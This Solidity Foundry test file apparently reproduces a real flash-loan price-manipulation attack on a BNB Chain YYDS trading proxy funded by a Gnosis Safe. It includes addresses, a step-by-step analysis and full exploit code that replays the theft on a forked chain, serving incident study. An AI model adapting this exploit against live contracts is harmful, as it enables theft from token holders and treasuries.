// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~69.1K USDT (the attacker swapped it to 161.85 BNB)
// Attacker : https://bscscan.com/address/0xa0ccd7c80058ade6c1fa1a88c00493dc28ec201d
// Attack Contract : https://bscscan.com/address/0x3432895386431e883163764e93ea08eb948a1e27
// Vulnerable Contract : https://bscscan.com/address/0x812b8b239e551fbe987d02e6c7fcbc5e49894880
// Attack Tx : https://bscscan.com/tx/0xeef71d0eb5513e120ba11a70b7fd8a36cb567ce0af35e65994f4ab85f24701f1

// @Info
// Vulnerable Contract Code : not verified (ERC1967 proxy 0x812b8b23..., implementation 0x1f4671e52d5902e75953c8b05d48a8945cefcfb7)
// Victim : https://bscscan.com/address/0x5a1204f50857f4ce152a2e11401d68d30aeb7d14 (Gnosis Safe that funds the proxy)
// YYDS token : https://bscscan.com/address/0x9dafb5c77863f9d690460a0a8ee488c3a3645021#code
// YYDS/USDT pair : https://bscscan.com/address/0x727de295beb49d54520662d5d3c62f16818ca88b

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2132822151648657542
//
// The proxy is a public trading entry for YYDS. After the caller's swap on the YYDS/USDT pair it makes the opposite
// trade with the funds of a Gnosis Safe that has approved it, sized from the pair's current reserves:
//   buy  (selector 0x7ddbdfee): the Safe sells YYDS into the pair and takes 91.125% of the caller's USDT back out.
//   sell (selector 0x17961b24): the Safe pays USDT into the pair and buys YYDS back.
// In the attack transaction no reference-price check stopped these trades, and the proxy was called 72 times in a row.
//
// Attack steps (all in one transaction):
//   1. Flash borrow 500,000 USDT from Lista DAO Moolah.
//   2. Buy through the proxy 60 times, 5,000 USDT each. The Safe sells 33.85M YYDS into the pair at about 0.008 USDT.
//   3. Buy YYDS directly on PancakeSwap with 200,000 USDT, which pushes the pair price to about 1 USDT.
//   4. Sell through the proxy 12 times. The Safe pays 334,963 USDT to buy back 0.37M YYDS, about 0.9 USDT each.
//   5. Sell the remaining YYDS into the pair and repay the flash loan.
// Result of the attack transaction: Safe -61,588 USDT and -33.48M YYDS, pair -7,533 USDT, attacker +69,121.66 USDT.
//
// Run with --evm-version cancun: the proxy call reverts under shanghai.
//
// The proxy implementation is not verified, so the two entry points are called by selector with the arguments of the
// attack transaction (amount, 1, deadline), and the 12 sell amounts are the ones the attacker used.

interface IYYDSToken {
    function balanceOf(
        address account
    ) external view returns (uint256);
    function approve(
        address spender,
        uint256 amount
    ) external returns (bool);
}

interface IYYDSMoolah {
    function flashLoan(
        address token,
        uint256 assets,
        bytes calldata data
    ) external;
}

interface IYYDSRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract YYDS_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 139_464_518 - 1;

    IYYDSToken constant USDT = IYYDSToken(0x55d398326f99059fF775485246999027B3197955);
    IYYDSToken constant YYDS = IYYDSToken(0x9DAfb5c77863f9D690460a0A8ee488c3a3645021);
    IYYDSMoolah constant MOOLAH = IYYDSMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IYYDSRouter constant ROUTER = IYYDSRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    address constant PROXY = 0x812b8b239e551fbe987d02E6c7fcBC5e49894880;
    address constant SAFE = 0x5A1204f50857f4Ce152A2E11401d68D30aEb7d14;

    bytes4 constant PROXY_BUY = 0x7ddbdfee; // (uint256 usdtIn, uint256 minOut, uint256 deadline)
    bytes4 constant PROXY_SELL = 0x17961b24; // (uint256 yydsIn, uint256 minOut, uint256 deadline)

    function setUp() public {
        vm.createSelectFork("bsc", blocknumToForkFrom);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(YYDS), "YYDS");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(PROXY, "YYDS trading proxy");
        vm.label(SAFE, "Gnosis Safe (victim)");
    }

    function testExploit() public balanceLog {
        // The default test contract address already holds 26.54 USDT on BSC at this block, so profit is a difference.
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 safeUsdtBefore = USDT.balanceOf(SAFE);
        uint256 safeYydsBefore = YYDS.balanceOf(SAFE);

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), 500_000 ether, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("Attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("Safe USDT lost", safeUsdtBefore - USDT.balanceOf(SAFE), 18);
        emit log_named_decimal_uint("Safe YYDS lost", safeYydsBefore - YYDS.balanceOf(SAFE), 18);
        // Same figure as the attack transaction, which swapped exactly this much USDT to BNB at the end.
        assertEq(profit, 69_121_664_448_118_285_291_177, "profit differs from the attack transaction");
        assertEq(YYDS.balanceOf(address(this)), 0, "YYDS left over");
    }

    function onMoolahFlashLoan(
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(MOOLAH), "only Moolah");
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(PROXY, type(uint256).max);
        YYDS.approve(address(ROUTER), type(uint256).max);
        YYDS.approve(PROXY, type(uint256).max);

        // Step 2: 60 buys through the proxy.
        for (uint256 i = 0; i < 60; i++) {
            _callProxy(PROXY_BUY, 5000 ether);
        }

        // Step 3: direct buy on PancakeSwap pushes the YYDS price up.
        _swap(address(USDT), address(YYDS), 200_000 ether);

        // Step 4: 12 sells through the proxy, amounts of the attack transaction.
        uint256[12] memory sells = [
            uint256(32_351_253_746_610_245_297_276),
            32_290_723_441_380_086_829_136,
            32_230_382_448_695_360_581_786,
            32_170_229_938_598_004_544_278,
            32_110_265_085_811_227_728_249,
            32_050_487_069_707_226_549_919,
            31_990_895_074_275_164_381_844,
            31_931_488_288_089_411_798_896,
            31_872_265_904_278_045_069_307,
            31_813_227_120_491_600_467_728,
            31_754_371_138_872_082_012_980,
            31_695_697_166_022_220_258_645
        ];
        for (uint256 i = 0; i < sells.length; i++) {
            _callProxy(PROXY_SELL, sells[i]);
        }

        // Step 5: dump the rest. Moolah pulls the 500,000 USDT back after this callback returns.
        _swap(address(YYDS), address(USDT), YYDS.balanceOf(address(this)));
    }

    function _callProxy(
        bytes4 selector,
        uint256 amount
    ) internal {
        (bool ok,) = PROXY.call(abi.encodeWithSelector(selector, amount, uint256(1), block.timestamp));
        require(ok, "proxy call failed");
    }

    function _swap(
        address from,
        address to,
        uint256 amount
    ) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
